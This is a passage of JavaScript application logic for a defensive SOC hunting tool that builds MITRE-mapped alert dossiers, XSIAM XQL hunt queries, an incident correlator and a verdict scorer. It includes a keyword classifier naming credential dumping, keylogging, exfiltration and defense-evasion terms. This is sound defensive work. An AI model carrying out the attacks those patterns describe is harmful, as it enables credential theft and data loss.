/* IntelHunt — application logic
   © Hessa Albaqami. All rights reserved. */

/* ================= utilities ================= */
const $=s=>document.querySelector(s), $$=s=>[...document.querySelectorAll(s)];
const esc=s=>String(s).replace(/[&<>"]/g,c=>({"&":"&amp;","<":"&lt;",">":"&gt;",'"':"&quot;"}[c]));
const sevColor={Critical:"var(--crit)",High:"var(--high)",Medium:"var(--med)",Low:"var(--low)"};
const SEVN={Critical:4,High:3,Medium:2,Low:1};
const tacName=id=>(TACTICS.find(t=>t[0]===id)||[])[1];
const tacIdx=id=>TACTICS.findIndex(t=>t[0]===id);
const byName=n=>A.find(a=>a.n===n);
function toast(m){const t=$("#toast");t.textContent=m;t.classList.add("show");clearTimeout(t._h);t._h=setTimeout(()=>t.classList.remove("show"),1600)}
function copyText(text,el){
  const sel=()=>{if(!el)return;if(el.select){el.select()}else{const r=document.createRange();r.selectNodeContents(el);const s=getSelection();s.removeAllRanges();s.addRange(r)}toast("Selected. Press Ctrl+C")};
  try{navigator.clipboard.writeText(text).then(()=>toast("Copied")).catch(sel)}catch(e){sel()}
}
const store={get(k,d){try{const v=localStorage.getItem(k);return v?JSON.parse(v):d}catch(e){return d}},set(k,v){try{localStorage.setItem(k,JSON.stringify(v))}catch(e){}}};
$("#yr").textContent=new Date().getFullYear();document.querySelectorAll(".yr2").forEach(e=>e.textContent=new Date().getFullYear());

/* ================= navigation ================= */
const IC={
 home:'<path d="M3 11l9-7 9 7v9a1 1 0 0 1-1 1h-5v-6H9v6H4a1 1 0 0 1-1-1z"/>',
 hunt:'<circle cx="11" cy="11" r="7"/><path d="m20 20-4-4"/>',
 logs:'<rect x="3" y="4" width="18" height="16" rx="2"/><path d="M7 9h2M11 9h6M7 13h2M11 13h4M7 17h2M11 17h6"/>',
 logparse:'<path d="M4 6h16M4 12h10M4 18h7"/><circle cx="18" cy="16" r="3"/><path d="m20.2 18.2 1.8 1.8"/>',
 correlate:'<circle cx="6" cy="6" r="2.5"/><circle cx="18" cy="6" r="2.5"/><circle cx="12" cy="18" r="2.5"/><path d="M8 7l3 9M16 7l-3 9M8.5 6h7"/>',
 copilot:'<path d="M12 3v18M3 12h18"/><circle cx="12" cy="12" r="8"/>',
 ask:'<path d="M4 5h16v11H8l-4 4z"/>',
 cmd:'<path d="m4 17 6-5-6-5M12 19h8"/>',
 ioc:'<path d="M12 2 4 6v6c0 5 3.5 8.5 8 10 4.5-1.5 8-5 8-10V6z"/>',
 report:'<path d="M6 2h9l5 5v15H6z"/><path d="M14 2v6h6M9 13h8M9 17h6"/>',
 academy:'<path d="M2 9l10-5 10 5-10 5z"/><path d="M6 11v5c3 2.5 9 2.5 12 0v-5M22 9v6"/>',
 xsiam:'<rect x="3" y="3" width="7" height="7" rx="1"/><rect x="14" y="3" width="7" height="7" rx="1"/><rect x="3" y="14" width="7" height="7" rx="1"/><rect x="14" y="14" width="7" height="7" rx="1"/>',
 xql:'<path d="M8 6 3 12l5 6M16 6l5 6-5 6"/>',
 events:'<path d="M4 4h16v16H4zM4 9h16M9 4v16"/>',
 guide:'<path d="M4 4h7a3 3 0 0 1 3 3v13a2 2 0 0 0-2-2H4zM20 4h-5a3 3 0 0 0-3 3"/>',
 matrix:'<path d="M3 3h18v18H3zM3 9h18M3 15h18M9 3v18M15 3v18"/>'
};
const NAV=[
 ["Overview",[["home","Command Center","Overview, quick search and recent work."]]],
 ["Investigate",[["hunt","Alert Hunt","Explanation, insights, XSIAM hunt path and XQL for each alert."],["logs","Log Lab","Replay sample Windows and Linux attack logs and decode every line."],["correlate","Incident Correlator","Turn a set of alerts into a kill chain and attack hypothesis."],["copilot","Verdict Copilot","Score your evidence and get the next move."]]],
 ["Automate",[["ask","Ask → XQL","Write a hunt in English, get XQL with each line explained."],["cmd","Command Analyzer","Decode, score and map any command line to MITRE."],["logparse","Log Parser","Paste any Windows or Linux log: parsed, explained, hunted."],["ioc","IOC Hunter","Extract indicators from text and build fleet-wide hunts."],["report","Report Builder","Incident reports, executive briefs and intern case studies, graded live."]]],
 ["Train",[["academy","Intern Academy","Log games, case files, badges and a 30-day path for SOC interns."]]],
 ["Knowledge",[["xsiam","XSIAM Deep Dive","Every XSIAM module and the insights it gives you."],["xql","XQL Reference","Stages, functions, fields and hunting patterns."],["events","Event ID Reference","Windows events every analyst should know."],["guide","Platform Guide","Workflow, triage questions and pivoting."],["matrix","ATT&CK Map","All alerts placed on the MITRE matrix."]]]
];
const svg=(id,s=16)=>`<svg width="${s}" height="${s}" viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="1.8" stroke-linecap="round" stroke-linejoin="round">${IC[id]}</svg>`;
$("#nav").innerHTML=NAV.map(([g,items])=>`<div class="navgroup"><h6>${g}</h6>${items.map(([id,nm])=>`<a href="#${id}" data-v="${id}">${svg(id)}<span>${nm}</span>${id==="hunt"?`<span class="cnt">${A.length}</span>`:""}</a>`).join("")}</div>`).join("");
const VIEWS=NAV.flatMap(g=>g[1].map(i=>i[0]));
function route(){
  const v=VIEWS.includes(location.hash.slice(1))?location.hash.slice(1):"home";
  VIEWS.forEach(x=>$("#v-"+x).hidden=x!==v);
  $$("#nav a").forEach(a=>a.dataset.v===v?a.setAttribute("aria-current","page"):a.removeAttribute("aria-current"));
  if(v==="copilot")calc();
  if(v==="report")buildReport();
  if(v==="home")renderHome();
  const it=NAV.flatMap(g=>g[1]).find(i=>i[0]===v);$("#curPage").textContent=it?it[1]:"";
  closeMenu();
  requestAnimationFrame(()=>DG.redraw($("#v-"+v)));
}
/* mobile drawer */
function openMenu(){$("#rail").classList.add("open");$("#scrim").hidden=false;$("#menuBtn").setAttribute("aria-expanded","true");document.documentElement.classList.add("noscroll");const c=$("#nav a[aria-current]");setTimeout(()=>(c||$("#menuClose")).focus({preventScroll:true}),60)}
function closeMenu(){const r=$("#rail");if(!r||!r.classList.contains("open"))return;r.classList.remove("open");$("#scrim").hidden=true;$("#menuBtn").setAttribute("aria-expanded","false");document.documentElement.classList.remove("noscroll")}
$("#menuBtn").onclick=()=>$("#rail").classList.contains("open")?closeMenu():openMenu();
$("#menuClose").onclick=closeMenu;$("#scrim").onclick=closeMenu;
$("#nav").addEventListener("click",e=>{if(e.target.closest("a"))closeMenu()});
document.addEventListener("keydown",e=>{if(e.key==="Escape")closeMenu()});
matchMedia("(min-width:961px)").addEventListener("change",e=>{if(e.matches)closeMenu()});
window.addEventListener("hashchange",()=>{route();window.scrollTo(0,0)});
function go(v){if(location.hash.slice(1)===v)route();else location.hash=v}
window.dgGo=t=>{
  if(t.startsWith("alert:"))openAlert(byName(t.slice(6)));
  else if(t.startsWith("x:"))openX(t.slice(2));
  else if(VIEWS.includes(t))go(t);
};

/* ================= XQL rendering ================= */
const VARS={HOST:"",USER:"",IP:"",DOMAIN:"",HASH:""};
const VLABEL={HOST:"Hostname",USER:"Username",IP:"IP address",DOMAIN:"Domain",HASH:"SHA256"};
function hl(q){
  return q.split(/("[^"\n]*")/).map((part,i)=>{
    if(i%2)return '<span class="s">'+esc(part).replace(/&lt;(host|user|ip|domain|hash)&gt;/g,'<span class="v">&lt;$1&gt;</span>')+'</span>';
    let h=esc(part);
    h=h.replace(/\b(config|timeframe|dataset|datamodel|preset|filter|fields|comp|alter|sort|limit|dedup|join|union|bin|span|by|as|and|or|in|not|desc|asc|count|count_distinct|sum|min|max|avg|len|null|contains|incidr|extract_time|lowercase)\b/g,'\u0001$1\u0002');
    h=h.replace(/\b((?:ENUM|XDM_CONST)\.[A-Z_]+)/g,'\u0003$1\u0002');
    return h.replace(/\u0001/g,'<span class="k">').replace(/\u0003/g,'<span class="f">').replace(/\u0002/g,'</span>');
  }).join("");
}
const fill=q=>q.replace(/\{(HOST|USER|IP|DOMAIN|HASH)\}/g,(m,k)=>VARS[k]||("<"+k.toLowerCase()+">"));
function xqlBlocks(target,list){
  target.innerHTML=list.map((x,i)=>`<div class="xql"><div class="xqlh"><span>${esc(x[0])}</span><button class="btn ghost sm" data-i="${i}">Copy</button></div><pre class="code">${hl(fill(x[1]))}</pre></div>`).join("");
  target.querySelectorAll(".xqlh button").forEach(b=>b.onclick=()=>copyText(fill(list[+b.dataset.i][1]),b.closest(".xql").querySelector("pre")));
}
const varMap={};
const varRenderers={forEach:f=>Object.values(varMap).forEach(f)};
function varInputs(target,onChange){
  const draw=()=>{target.innerHTML=Object.keys(VARS).map(k=>`<label for="${target.id}-${k}">${VLABEL[k]}<input class="field" id="${target.id}-${k}" data-k="${k}" value="${esc(VARS[k])}" placeholder="${k.toLowerCase()}"></label>`).join("");
    target.querySelectorAll("input").forEach(i=>i.addEventListener("input",e=>{VARS[e.target.dataset.k]=e.target.value.trim();onChange();varRenderers.forEach(r=>r!==draw&&r.sync())}))};
  draw.sync=()=>{target.querySelectorAll("input").forEach(i=>{i.value=VARS[i.dataset.k]});onChange()};
  varMap[target.id]=draw;draw();onChange();
}

/* ================= search ================= */
function score(a,q){
  const words=q.toLowerCase().split(/[^a-z0-9.]+/).filter(w=>w.length>1);
  if(!words.length)return 0;
  const hay=(a.n+" "+a.k+" "+a.t+" "+a.tn+" "+a.c).toLowerCase(), nm=a.n.toLowerCase();
  let s=0;words.forEach(w=>{if(nm.includes(w))s+=3;else if(hay.includes(w))s+=2;else if(w.length>3&&hay.includes(w.slice(0,4)))s+=1});
  return s/words.length;
}
const search=q=>A.map(a=>({a,s:score(a,q)})).filter(r=>r.s>=1).sort((x,y)=>y.s-x.s||SEVN[y.a.s]-SEVN[x.a.s]);
const RULES=[
 [/ransom|encrypt|wipe|shadow|destroy|service stop|deface|miner/i,"Impact"],
 [/exfil|upload|leak|outbound|usb copy/i,"Exfiltration"],
 [/beacon|c2|dns|tunnel|tor|proxy|callback|malicious ip|download|remote access tool|dga/i,"Command & Control"],
 [/archive|staging|staged|collect|share access|screenshot|clipboard/i,"Collection"],
 [/lateral|psexec|rdp|smb|pass the|remote service|winrm|dcom|ssh/i,"Lateral Movement"],
 [/cred|password|hash|lsass|kerber|ticket|ntlm|mfa|brute|spray|keylog/i,"Credential Access"],
 [/scan|recon|enum|discover|whoami/i,"Discovery"],
 [/persist|schedul|service|run key|startup|autorun|web ?shell|account creat|cron/i,"Persistence"],
 [/privilege|elevat|uac|admin group|inject|token|sudo|driver/i,"Privilege Escalation"],
 [/tamper|disable|evas|obfusc|log clear|bypass|rundll|regsvr|masquerad|amsi/i,"Defense Evasion"],
 [/phish|email|exploit|vpn|login|travel|valid account|attachment/i,"Initial Access"],
 [/powershell|script|macro|exec|cmd|malware|payload|wmi/i,"Execution"]
];
function classify(q){
  const r=RULES.find(r=>r[0].test(q));const cat=r?r[1]:"Execution";
  const twin=A.filter(a=>a.c===cat).sort((x,y)=>score(y,q)-score(x,q))[0];
  return {...twin,n:q,ai:true,base:twin.n,sum:`"${q}" is not in the library yet. From its wording it maps to ${cat} (${tacName(twin.ta)}). The hunt path below comes from the closest match, "${twin.n}". Confirm the mapping against the alert details in XSIAM.`};
}
function suggRow(a,i,on){return `<button data-i="${i}" class="${on?"on":""}"><span class="sev ${a.s}">${a.s[0]}</span><span class="nm">${esc(a.n)}<br><span class="tid">${a.t} · ${esc(a.c)}</span></span></button>`}
function bindSearch(input,box,onPick,withAI){
  let hi=-1,res=[];
  const draw=()=>{
    const v=input.value.trim();res=v?search(v).slice(0,8):[];
    if(!v){box.hidden=true;return}
    const html=res.map((r,i)=>suggRow(r.a,i,i===hi)).join("")+(withAI?`<button data-ai="1"><span class="aiTag">AI</span><span class="nm">Classify "${esc(v)}" as a new alert</span></button>`:"");
    if(!html){box.hidden=true;return}
    box.innerHTML=html;box.hidden=false;
    box.querySelectorAll("button").forEach(b=>b.onmousedown=e=>{e.preventDefault();onPick(b.dataset.ai?classify(v):res[+b.dataset.i].a);box.hidden=true});
  };
  const enter=()=>{const v=input.value.trim();if(!v)return;
    const pick=hi>=0&&res[hi]?res[hi].a:(res.length&&res[0].s>=1.5?res[0].a:(withAI?classify(v):(res[0]&&res[0].a)));
    if(pick)onPick(pick);box.hidden=true;input.blur()};
  input.addEventListener("input",()=>{hi=-1;draw()});
  input.addEventListener("focus",draw);
  input.addEventListener("blur",()=>setTimeout(()=>box.hidden=true,150));
  input.addEventListener("keydown",e=>{
    if(e.key==="ArrowDown"){hi=Math.min(hi+1,res.length-1);draw();e.preventDefault()}
    else if(e.key==="ArrowUp"){hi=Math.max(hi-1,-1);draw();e.preventDefault()}
    else if(e.key==="Enter")enter();
    else if(e.key==="Escape")box.hidden=true;
  });
  return ()=>{res=search(input.value.trim());enter()};
}

/* ================= Alert Hunt dossier ================= */
const L2X={inc:"incidents",art:"overview",ins:"overview",exec:"overview",wr:"overview",cgo:"causality",tl:"timeline",xql:"xql",net:"xql",tim:"tim",asset:"assets",ident:"identity",ac:"action",lt:"live",pb:"playbooks",vuln:"vuln",rules:"bioc"};
let current=null;
function remember(a){if(a.ai)return;let r=store.get("ih_recent",[]);r=[a.n,...r.filter(x=>x!==a.n)].slice(0,8);store.set("ih_recent",r)}
function openAlert(a,nav=true){
  current=a;remember(a);renderDossier(a);
  $("#q").value=a.n;$("#sugg").hidden=true;
  $$("#cats .cat").forEach(c=>c.classList.toggle("on",c.dataset.c===a.c));
  if(nav){go("hunt");window.scrollTo(0,0)}
}
function renderDossier(a){
  const i=tacIdx(a.ta), prev=TACTICS[i-1], next=TACTICS[i+1];
  const ci=CATINFO[a.c];
  const pick=t=>t?A.filter(x=>x.ta===t[0]).sort((p,q)=>SEVN[q.s]-SEVN[p.s]).slice(0,3):[];
  const stepHtml=(lbl,name,list,now)=>`<div class="step${now?" now":""}"><span class="lbl2">${lbl}</span><span class="tn">${esc(name)}</span>${now?`<span class="muted small">This alert sits here</span>`:list.length?list.map(x=>`<button class="linkbtn" data-n="${esc(x.n)}">${esc(x.n)}</button>`).join(""):`<span class="muted small">${lbl==="Before"?"This is the entry point of the chain.":"This is the final stage of the chain."}</span>`}</div>`;
  const tone={Critical:"crit",High:"high",Medium:"steel",Low:"low"}[a.s];
  $("#dossier").innerHTML=`
  <div class="panel dhead" style="--sevc:${sevColor[a.s]}">
    <div class="dtitle"><div style="min-width:0;display:grid;gap:6px">
      <div class="eyebrow">${a.ai?'<span class="aiTag">AI CLASSIFIED</span>':esc(a.c)}</div>
      <h2>${esc(a.n)}</h2></div>
      <div class="row"><span class="sev ${a.s}">${a.s}</span><button class="btn ghost sm" id="toCor">Add to correlator</button><button class="btn sm" id="toCop">Score verdict →</button></div>
    </div>
    <p class="summary">${esc(a.sum)}</p>
    <dl class="facts">
      <div class="fact"><dt>Category</dt><dd>${esc(a.c)}</dd></div>
      <div class="fact"><dt>ATT&amp;CK tactic</dt><dd><span class="mono">${a.ta}</span> ${esc(tacName(a.ta))}</dd></div>
      <div class="fact"><dt>Technique</dt><dd><a href="https://attack.mitre.org/techniques/${a.t.replace(".","/")}/" target="_blank" rel="noopener"><span class="mono">${a.t}</span></a> ${esc(a.tn)}</dd></div>
      <div class="fact"><dt>Hunt plan</dt><dd><span class="mono">${a.w.length}</span> XSIAM locations · <span class="mono">${a.x.length}</span> queries</dd></div>
    </dl>
  </div>

  <div class="panel"><div class="panel-h"><h3>Insight map</h3><span class="muted small">What this alert can tell you once you investigate it</span></div>
    ${DG.mindmap(a.t,[...a.ins.map(t=>({t})),{t:"When it is benign",s:a.fp},{t:"When to escalate",s:a.esc}],{kicker:"MITRE technique",sub:a.tn})}
  </div>

  <div class="panel"><div class="panel-h"><h3>Kill chain position</h3><span class="muted small">Click any stage to see its alerts</span></div>
    ${DG.chevrons((t,j)=>({cls:j===i?"now":Math.abs(j-i)===1?"near":"",badge:A.filter(x=>x.ta===t[0]).length}))}
    <div class="cv-leg"><span><i style="background:var(--gold)"></i>This alert</span><span><i style="background:rgba(147,172,201,.4)"></i>Usually right before / after</span></div>
    <div id="kcList" style="margin-top:14px"></div>
  </div>

  <div class="cols">
    <div class="panel"><div class="panel-h"><h3>Hunt path in XSIAM</h3><span class="muted small" id="hp"></span></div>
      <div class="prog"><i id="hpb"></i></div>
      <ol class="hunt">${a.w.map((w,j)=>`<li><label><input type="checkbox" id="h${j}"><span class="vt-dot">${j+1}</span><div><div class="where">${esc(L[w[0]][0])}</div><div class="path">${esc(L[w[0]][1])}</div><div class="look"><b>Look for</b>${esc(w[1])}</div>${L2X[w[0]]?`<button class="linkbtn small" data-x="${L2X[w[0]]}" style="margin-top:4px">How this view works →</button>`:""}</div></label></li>`).join("")}</ol>
    </div>
    <div class="panel">
      <div class="panel-h"><h3>XQL hunts</h3><span class="muted small">Fill the context once; every query updates</span></div>
      <div class="vars" id="dv"></div>
      <div id="xqls"></div>
    </div>
  </div>

  <div class="panel">
    <div class="panel-h"><h3>How ${esc(a.c)} attacks unfold</h3><span class="muted small">Attacker goal: ${esc(ci.goal)}</span></div>
    ${DG.flow([...ci.seq.map((s,j)=>({k:"Step "+(j+1),t:s,tone:j===ci.seq.length-1?"crit":""})),])}
    <div class="dg-cap" style="margin-top:16px">Evidence that matters most</div>
    <div class="ev-chips">${ci.evidence.map(e=>`<span class="ev-chip">${esc(e)}</span>`).join("")}</div>
  </div>

  <div class="panel"><div class="panel-h"><h3>Response playbook</h3><span class="muted small">Once the verdict is true positive</span></div>
    ${DG.flow([{k:"Minutes",t:"Contain",list:ci.contain,tone:"crit"},{k:"Hours",t:"Eradicate",list:ci.eradicate,tone:"high"},{k:"Days",t:"Recover",list:ci.recover,tone:"low"}])}
  </div>

  <div class="panel"><div class="panel-h"><h3>Hunt the neighbours</h3><span class="muted small">Alerts from the stages just before and after</span></div>
    <div class="chain">${stepHtml("Before",prev?prev[1]:"Entry point",pick(prev))}${stepHtml("Now",TACTICS[i][1],[],true)}${stepHtml("Next",next?next[1]:"Final stage",pick(next))}</div>
  </div>`;
  const kc=ta=>{const list=A.filter(x=>x.ta===ta).sort((p,q)=>SEVN[q.s]-SEVN[p.s]);$("#kcList").innerHTML=`<div class="dg-cap">${esc(tacName(ta))} · ${list.length} alerts</div><div class="row">${list.map(x=>`<button class="chip${x.n===a.n?" on":""}" data-n="${esc(x.n)}">${esc(x.n)}</button>`).join("")}</div>`;$$("#kcList .chip").forEach(b=>b.onclick=()=>openAlert(byName(b.dataset.n)))};
  $$("#dossier .cv").forEach(b=>b.onclick=()=>kc(b.dataset.ta));
  kc(a.ta);
  requestAnimationFrame(()=>DG.redraw($("#dossier")));
  const draw=()=>xqlBlocks($("#xqls"),a.x);
  varInputs($("#dv"),draw);
  const upd=()=>{const n=$$(".hunt input:checked").length;$("#hp").textContent=`${n}/${a.w.length} checked`;$("#hpb").style.width=(n/a.w.length*100)+"%"};
  $$(".hunt input").forEach(x=>x.addEventListener("change",upd));upd();
  $$("#dossier .chain .linkbtn").forEach(b=>b.onclick=()=>openAlert(byName(b.dataset.n)));
  $$("#dossier .hunt .linkbtn").forEach(b=>b.onclick=e=>{e.preventDefault();openX(b.dataset.x)});
  const real=a.ai?byName(a.base):a;
  $("#toCop").onclick=()=>{setCop(real);go("copilot")};
  $("#toCor").onclick=()=>{addCor(real);toast("Added to Incident Correlator")};
}
$("#go").onclick=bindSearch($("#q"),$("#sugg"),a=>openAlert(a,false),true);
bindSearch($("#hq"),$("#hsugg"),a=>openAlert(a),true);
$("#cats").innerHTML=Object.keys(CATS).map(c=>`<button class="cat" style="--cc:${CATS[c]}" data-c="${esc(c)}">${esc(c)}<span>${A.filter(a=>a.c===c).length}</span></button>`).join("");
$$("#cats .cat").forEach(b=>b.onclick=ev=>{
  ev.stopPropagation();
  const list=A.filter(a=>a.c===b.dataset.c).sort((p,q)=>SEVN[q.s]-SEVN[p.s]),box=$("#sugg");
  box.innerHTML=list.map((a,i)=>suggRow(a,i)).join("");box.hidden=false;
  box.querySelectorAll("button").forEach(x=>x.onclick=()=>{openAlert(list[+x.dataset.i],false);box.hidden=true});
});
document.addEventListener("click",e=>{if(!e.target.closest(".search"))$$(".sugg").forEach(s=>s.hidden=true)});

/* ================= Command Center ================= */
function renderHome(){
  const q=A.reduce((n,a)=>n+a.x.length,0);
  $("#homeStats").innerHTML=[[A.length,"Alert hunt guides"],[new Set(A.map(a=>a.t)).size,"MITRE techniques"],["12","Tactics covered"],[q,"Ready XQL hunts"],[XSIAM.length,"XSIAM modules explained"],[EVENTS.length,"Event IDs documented"]].map(s=>`<div class="stat"><div class="n">${s[0]}</div><div class="l">${s[1]}</div></div>`).join("");
  $("#homeTools").innerHTML=NAV.slice(1).flatMap(([g,items])=>items.filter(i=>i[0]!=="matrix").map(([id,nm,d])=>`<a class="tool" href="#${id}"><span class="ic">${svg(id,18)}</span><span class="grp">${g}</span><h4>${nm}</h4><p>${d}</p></a>`)).join("");
  $("#homeRing").innerHTML=DG.ring("Detect to document",[{t:"Triage",s:"Alert Hunt",go:"hunt"},{t:"Correlate",s:"Incident Correlator",go:"correlate"},{t:"Analyze",s:"Command · Log Parser",go:"logparse"},{t:"Hunt",s:"Ask → XQL · IOC Hunter",go:"ask"},{t:"Decide",s:"Verdict Copilot",go:"copilot"},{t:"Document",s:"Report Builder",go:"report"}]);
  const per=TACTICS.map(t=>({t:t[1],v:A.filter(a=>a.ta===t[0]).length}));
  $("#homeBars").innerHTML=DG.bars(per,Math.max(...per.map(p=>p.v)));
  const crit=A.filter(a=>a.s==="Critical").slice(0,8);
  $("#homeCrit").innerHTML=crit.map(a=>`<li><span class="sev Critical">C</span><button class="linkbtn" style="font-size:14px;color:var(--fg)" data-n="${esc(a.n)}">${esc(a.n)}</button><span class="mono dim small">${a.t}</span></li>`).join("");
  let rec=store.get("ih_recent",[]).map(byName).filter(Boolean);
  if(!rec.length)rec=["Suspicious PowerShell Encoded Command","Beaconing to Rare External Domain","Password Spraying","Kerberoasting Activity"].map(byName);
  $("#homeRecent").innerHTML=rec.map(a=>`<li><span class="sev ${a.s}">${a.s[0]}</span><button class="linkbtn" style="font-size:14px;color:var(--fg)" data-n="${esc(a.n)}">${esc(a.n)}</button><span class="dim small">${esc(a.c)}</span></li>`).join("");
  $$("#homeCrit .linkbtn,#homeRecent .linkbtn").forEach(b=>b.onclick=()=>openAlert(byName(b.dataset.n)));
}

/* ================= Correlator ================= */
let COR=[];
function addCor(a){if(!COR.includes(a))COR.push(a);renderCor()}
bindSearch($("#cq"),$("#csugg"),a=>{addCor(a);$("#cq").value=""},false);
$("#cClear").onclick=()=>{COR=[];renderCor()};
function corAnalysis(){
  const sorted=[...COR].sort((x,y)=>tacIdx(x.ta)-tacIdx(y.ta));
  const hit=new Set(sorted.map(a=>a.ta));
  const maxS=Math.max(0,...sorted.map(a=>SEVN[a.s]));
  const risk=Math.min(100,maxS*15+hit.size*8+sorted.length*3);
  const has=c=>sorted.some(a=>a.c===c);
  let h,w;
  if(has("Impact")){h="Ransomware or destructive attack in progress";w="Impact-stage activity is present. Contain every affected host now, then trace back to the entry point."}
  else if(has("Exfiltration")||(has("Collection")&&has("Command & Control"))){h="Data theft operation";w="Collection and outbound activity point to data leaving the network. Measure what left and block the destination."}
  else if(has("Credential Access")&&has("Lateral Movement")){h="Hands-on-keyboard intrusion";w="Stolen credentials are being used to move between hosts. Expect privilege escalation and impact next."}
  else if(has("Credential Access")&&has("Initial Access")){h="Account takeover";w="An external entry followed by credential activity. Reset the account and review its sessions."}
  else if(has("Command & Control")){h="Established implant";w="A remote channel is active. Find the implant and every host it reached."}
  else if(has("Initial Access")||has("Execution")){h="Early-stage compromise";w="Activity is still near the entry point. Fast containment here prevents the rest of the chain."}
  else if(sorted.length){h="Isolated suspicious activity";w="Not enough stages for a full chain. Validate each alert on its own."}
  else{h="Waiting for alerts";w="Add the alerts from one incident to build the hypothesis."}
  return {sorted,hit,risk,h,w};
}
function renderCor(){
  const {sorted,hit,risk,h,w}=corAnalysis();
  $("#csel").innerHTML=sorted.map(a=>`<span class="tag"><span class="sev ${a.s}">${a.s[0]}</span>${esc(a.n)}<button aria-label="Remove ${esc(a.n)}" data-n="${esc(a.n)}">×</button></span>`).join("")||'<span class="muted small">Search above to add the alerts from your incident.</span>';
  $$("#csel button").forEach(b=>b.onclick=()=>{COR=COR.filter(a=>a.n!==b.dataset.n);renderCor()});
  const cnt=t=>sorted.filter(a=>a.ta===t[0]).length, mx=Math.max(0,...TACTICS.map(cnt));
  $("#cRib").innerHTML=DG.chevrons(t=>({cls:cnt(t)?("hit"+(cnt(t)===mx&&mx>1?" max":"")):"",badge:cnt(t)||"·"}))+`<div class="cv-leg"><span><i style="background:rgba(229,99,108,.5)"></i>Stage observed in this incident</span><span><i style="background:var(--surface2);border:1px solid var(--line2)"></i>Not observed yet: hunt here</span></div>`;
  $$("#cRib .cv").forEach(b=>b.onclick=()=>{const al=A.filter(a=>a.ta===b.dataset.ta);$("#cq").value=tacName(b.dataset.ta);$("#cq").focus();$("#csugg").innerHTML=al.map((a,i)=>suggRow(a,i)).join("");$("#csugg").hidden=false;$$("#csugg button").forEach(x=>x.onmousedown=e=>{e.preventDefault();addCor(al[+x.dataset.i]);$("#cq").value="";$("#csugg").hidden=true})});
  $("#cRisk").textContent=`Incident risk ${risk}/100 · ${hit.size} of 12 tactics`;
  $("#cHyp").textContent=h;$("#cHyp").style.color=risk>=70?"var(--crit)":risk>=40?"var(--high)":"var(--med)";$("#cHypW").textContent=w;
  $("#cTl").outerHTML=`<div id="cTl">${sorted.length?DG.stepper(sorted.map(a=>({k:tacName(a.ta)+" · "+a.t,t:a.n,s:a.ins[0],tone:{Critical:"crit",High:"high",Medium:"",Low:"low"}[a.s]}))):'<p class="muted">No alerts yet.</p>'}</div>`;
  $$("#cTl .vt-b b").forEach((b,i)=>{b.classList.add("clk");b.onclick=()=>openAlert(sorted[i])});
  const last=sorted.length?Math.max(...sorted.map(a=>tacIdx(a.ta))):-1;
  const nxt=TACTICS.slice(last+1).filter(t=>!hit.has(t[0])).slice(0,3);
  $("#cNext").innerHTML=nxt.length?nxt.map(t=>{const al=A.filter(a=>a.ta===t[0]).sort((p,q)=>SEVN[q.s]-SEVN[p.s]).slice(0,3);return `<li><span><b>${esc(t[1])}</b><br>${al.map(a=>`<button class="linkbtn" data-n="${esc(a.n)}">${esc(a.n)}</button>`).join(" · ")}</span></li>`}).join(""):`<li><span>The chain already reaches its final stage. Focus on containment and on finding the entry point.</span></li>`;
  $$("#cNext .linkbtn").forEach(b=>b.onclick=()=>openAlert(byName(b.dataset.n)));
}
const COR_X=[["Full activity timeline for the host",X("24h")+`| filter agent_hostname = "{HOST}"\n| filter event_type in (ENUM.PROCESS, ENUM.NETWORK, ENUM.FILE, ENUM.REGISTRY)\n| fields _time, event_type, actor_process_image_name, action_process_image_command_line, action_remote_ip, action_file_path\n| sort asc _time`],
 ["Blast radius of the user",X("7d")+`| filter actor_effective_username = "{USER}"\n| comp count() as events, count_distinct(actor_process_image_name) as processes by agent_hostname\n| sort desc events`],
 ["Rare processes on the host",X("24h")+`| filter agent_hostname = "{HOST}" and event_type = ENUM.PROCESS\n| comp count() as runs, min(_time) as first_seen by action_process_image_name, action_process_image_sha256\n| sort asc runs\n| limit 25`],
 ["Every host that contacted the suspicious IP",X("30d")+`| filter action_remote_ip = "{IP}"\n| comp count() as conns, min(_time) as first_seen by agent_hostname, actor_process_image_name`]];
varInputs($("#cVars"),()=>xqlBlocks($("#cXql"),COR_X));
$("#cToReport").onclick=()=>{if(VARS.HOST&&!$("#rHosts").value)$("#rHosts").value=VARS.HOST;if(VARS.USER&&!$("#rUsers").value)$("#rUsers").value=VARS.USER;go("report")};

/* ================= Copilot ================= */
const QS=[["Multiple related alerts on the same host or user",20],["IOC (IP, domain, hash) has a bad reputation in Threat Intel Management",25],["Followed by lateral movement or new outbound connections",25],["Asset is critical: domain controller, server, executive device",15],["Account is privileged (admin, service, executive)",10],["Happened outside the user's normal hours",10],["Process is unsigned or runs from a user-writable path",15],["Command line is encoded or obfuscated",15],["Process is signed and expected for this host's role",-25],["Matches an approved change or admin task",-30],["Source is a known scanner, admin or service account",-15],["Same activity seen for months across many hosts (baseline)",-20]];
const BASE={Critical:60,High:45,Medium:30,Low:15};
let cop=byName("Credential Dumping via LSASS Access");
function setCop(a){cop=a;$("#cpAlert").value=a.n;calc()}
$("#cpAlert").innerHTML=Object.keys(CATS).map(c=>`<optgroup label="${esc(c)}">${A.filter(a=>a.c===c).map(a=>`<option>${esc(a.n)}</option>`).join("")}</optgroup>`).join("");
$("#cpAlert").onchange=e=>setCop(byName(e.target.value));
$("#cpQs").innerHTML=QS.map((q,i)=>`<label class="q"><input type="checkbox" id="cpq${i}"${i===0||i===6?" checked":""}><span>${esc(q[0])}</span><span class="w ${q[1]>0?"pos":"neg"}">${q[1]>0?"+":""}${q[1]}</span></label>`).join("");
$$("#cpQs input").forEach(i=>i.onchange=calc);
$("#cpOpen").onclick=()=>openAlert(cop);
$("#cpLog").onclick=()=>{const r=calc();if(!COR.includes(cop)){COR.push(cop);renderCor()}
  $("#rVerdict").value=r.score>=70?"True positive":r.score>=40?"Inconclusive":"False positive";$("#rConf").value=r.score>=85||r.score<=15?"High":"Medium";
  const n=$("#rNotes");n.value=(n.value?n.value+"\n":"")+`Verdict Copilot: ${cop.n} scored ${r.score}/100 (${r.v}).`;toast("Verdict added to the report");go("report")};
function calc(){
  let s=BASE[cop.s]||30;const why=[];
  QS.forEach((q,i)=>{if($("#cpq"+i).checked){s+=q[1];why.push(q[0].toLowerCase())}});
  s=Math.max(0,Math.min(100,s));
  let v,col,path;
